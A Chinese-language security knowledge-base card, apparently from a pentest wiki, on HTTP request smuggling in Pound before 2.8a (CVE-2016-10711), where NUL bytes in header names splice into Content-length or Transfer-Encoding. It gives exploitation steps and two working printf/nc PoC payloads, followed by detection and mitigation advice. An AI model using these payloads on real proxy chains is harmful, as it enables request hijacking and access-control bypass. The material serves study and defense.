---
id: web-generic-http-smuggling-pound-nul-header-name-concatenation
title: 'Pound 头名 NUL 字节跨行拼接走私（CVE-2016-10711）：Content-\0dummy: foo 与下一行 length: 56 拼成 Content-length: 56，Transfer-\0Mode: magic 与 Encoding: chunked 拼成 Transfer-Encoding'
type: scenario
domain: web
path: web/generic/http-smuggling
technique: pound-nul-header-name-concatenation-c-string-smuggling
tags:
- http-smuggling
- request-smuggling
- pound
- cve
- nul-byte
- c-string
- header-parsing
- content-length
- transfer-encoding
cve:
- CVE-2016-10711
severity: high
confidence: high
affected_versions: Pound < 2.8a（原文引 CVE 描述 before 2.8a）
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1354
  verified_at: '2026-12-17T09:38:05+08:00'
  notes: '已对照原文全文（无图片）核对：Pound 在消息头中遇到 NULL 字符后继续使用下一行消息头；Content-\0dummy: foo + length: 56 拼成 Content-length: 56（2 responses instead of 3）；length: 51 + Content-length: 0 变体同样 2 responses instead of 3；Transfer-\0Mode: magic + Encoding: chunked 拼成 Transfer-Encoding（3 responses instead of 2）；chunked,zorg 参数 chunk 模式不生效、chunked + obs-fold 续行参数 chunk 模式生效且续行原样转发；适用前提为前一个 actor 拒绝双 Content-Length 但放行 NUL；PoC printf/nc 与原文一致。CVE-2016-10711 与原文一致；原文明确写 2.8a 之前受影响，affected_versions 保留；无 sources/source_url。'
url: /docs/web/generic/http-smuggling/web-generic-http-smuggling-pound-nul-header-name-concatenation/
draft: false
kb_aliases:
- Pound NUL 头走私
- NUL 字节头名拼接
- 头名 NULL 截断拼接
- Content-\0dummy 拼接
- C 字符串 header 拼接
- CVE-2016-10711 NUL
---

## 一句话结论

Pound（< 2.8a，CVE-2016-10711）按 C 字符串解析请求头：头里一旦出现 NUL（`\0`），解析器不会报错，而是接着读下一行并把两段拼进同一个头名。于是 `Content-\0dummy: foo\r\nlength: 56\r\n` 被拼成 `Content-length: 56`（`dummy: foo` 被吞掉），`Transfer-\0Mode: magic\r\nEncoding: chunked\r\n` 被拼成 `Transfer-Encoding: chunked`；在「前一个 actor 拒绝重复 Content-Length、但放行 NUL 字节」的代理链里用这个变体替代普通双 CL 走私（原文流水线示例 2 responses instead of 3 / 3 responses instead of 2）。

## 原理

- C 字符串以 `\0` 结尾；Pound 用 C 写成。HTTP 请求里出现 NUL 本应报错，但按行拆头时若用 C 字符串函数处理，NUL 之后的内容在字符串里看不见。
- 原文观察：Pound 一旦在消息头中遇到 NULL 字符，解析器会**继续使用下一行**的消息头——NUL 截断的 `Content-` 与下一行 `length: 56` 接起来，正好构成合法头名 `Content-length`（值 56），同行的 `dummy: foo` 被一起吞掉。
- 拼出来的 `Content-length` 是消息里**第一个**长度头，命中 Pound「先读到的头定优先级」的规则（双 CL / TE-CL 并存时都取第一个），后面的 `Transfer-Encoding: chunked` 被忽略 → 按 56 字节 body 读，第二个请求被吞成 body。
- 适用场合：链上在前一个 actor **不支持**（拒绝）Double Content-Length，但**能支持 NUL 字符**（放行含 NUL 的头）时，用 NUL 拼接造出同样的双 CL 效果。
- 反向：`Transfer-\0Mode: magic` + `Encoding: chunked` 拼出排在 `Content-length: 57` 之前的 `Transfer-Encoding: chunked` → 按 chunked 解析（原文示例 3 responses instead of 2，第二个请求被 Pound "unmasked"）。
- 同一构造的其它参数：拼出的 TE 值为 `chunked,zorg`（非法）→ chunk 模式不生效；`Encoding: chunked\r\n zorg\r\n`（拼出后带 obs-fold 续行）→ chunk 模式生效，且 `\r\n zorg\r\n` 被原样转发给后端。

## 触发条件

- Pound < 2.8a 在链上做 HTTP 代理（SSL 终结器/负载均衡器），攻击者能控制原始字节（`printf` + `nc`）。
- 相邻 actor 放行含 NUL 字节的请求头（忽略 NUL 或原样转发），但对重复 Content-Length 走严格 400 —— 此时普通双 CL 用不上，NUL 拼接是替代品。
- 需要 `Content-\0dummy: foo` 与 `length: ...` 两行这样恰好拼出合法头名的组合（接起来无多余空白）。
- 与主卡相同：Pound 与相邻 actor 的解析结论不一致、连接被复用。

## 利用步骤

1. 确认 Pound 对 NUL 的行为：发含 `Content-\0dummy: foo\r\nlength: 56\r\n` 的请求，看它是否等价于 `Content-length: 56`。
2. 双 CL 的 NUL 变体：`Content-\0dummy: foo\r\nlength: 51\r\nContent-length: 0\r\n` → 拼出 Content-length: 51（第一个）+ 原 Content-length: 0 → Pound 取 51 → 后面的 `GET /tmp` 被当 body（2 responses instead of 3）。
3. 单个 NUL 拼接头 + TE：`Content-\0dummy: foo\r\nlength: 56\r\nTransfer-Encoding: chunked\r\n` → Pound 取拼出的 56 吞掉第二个请求（2 responses instead of 3）。
4. 反向（TE 变体）：`Transfer-\0Mode: magic\r\nEncoding: chunked\r\nContent-length: 57\r\n` → 拼出的 `Transfer-Encoding: chunked` 排在 CL 之前 → chunked 生效 → 3 responses instead of 2。
5. 再试两个参数：`Encoding: chunked,zorg`（chunk 模式不生效，回退 CL）；`Encoding: chunked\r\n zorg\r\n`（chunk 模式生效且 obs-fold 续行被原样转发）。

## PoC

```bash
# 2 responses instead of 3：Content-\0dummy + length: 56 拼成 Content-length: 56，第 2 个请求被当 body
printf 'GET / HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Content-\0dummy: foo\r\n'\
'length: 56\r\n'\
'Transfer-Encoding: chunked\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
'0\r\n'\
'\r\n'\
'GET /tmp HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
'GET /tests HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
| nc -q3 127.0.0.1 8080
```

```bash
# 3 responses instead of 2：Transfer-\0Mode + Encoding: chunked 拼成 Transfer-Encoding: chunked（排在 Content-length 之前）
printf 'GET / HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Transfer-\0Mode: magic\r\n'\
'Encoding: chunked\r\n'\
'Content-length: 57\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
'0\r\n'\
'\r\n'\
'GET /tmp/ HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
'GET /tests HTTP/1.1\r\n'\
'Host:localhost\r\n'\
'Dummy:Header\r\n'\
'\r\n'\
| nc -q3 127.0.0.1 8080
```

（原文注释：`Content-\0dummy` 版是「2nd query is wipped out by pound, used as a body」，`Transfer-\0Mode` 版是「2nd query is unmasked by pound」。）

## 变体与关联

- 同 CVE 主卡：[[web-generic-http-smuggling-pound-cve-2016-10711-parsing-differential]] —— 双 Content-Length 取首个头、TE/CL 头序优先、`chunked, zorg` 不报 400、obs-fold 原样转发。
- 通用双 Content-Length 走私：[[web-generic-http-smuggling-cl-cl-duplicate-content-length]]。
- 同类头名畸形解析差异：[[web-generic-http-smuggling-netty-header-name-space-cl-te]]（头名空格）、[[web-generic-http-smuggling-ats-header-name-space-cl-cache-poisoning]]（头名冒号前空格）。
- 变体：（1）`Encoding: chunked,zorg` → 拼出的 TE 值非法 → chunk 模式不生效，仍按 CL 读；（2）`Encoding: chunked\r\n zorg\r\n` → 拼出后带 obs-fold 续行 → chunk 模式生效，且 `\r\n zorg\r\n` 行被原样转发。
- 边界：上游 actor 若拒绝含 NUL 的请求头则本变体用不上，退回普通双 CL 或 CVE-2016-10711 的其它头序变体；CVE-2016-10711 修复版本为 2.8a / 2.8。

## 检测与防御

- 检测：请求头中出现 NUL 字节（`\x00`），尤其是头名以 `Content-` / `Transfer-` 截断后下一行接 `length:` / `Encoding:` 的拼接写法；含 NUL 的请求按行统计头数量与常规不同。
- 防御：升级 Pound 2.8 / 打补丁的 2.7.x；上游代理直接拒绝含 NUL 字节的请求头（RFC 9110 规定 field value 不得含 NUL）；转发前重新序列化请求头。
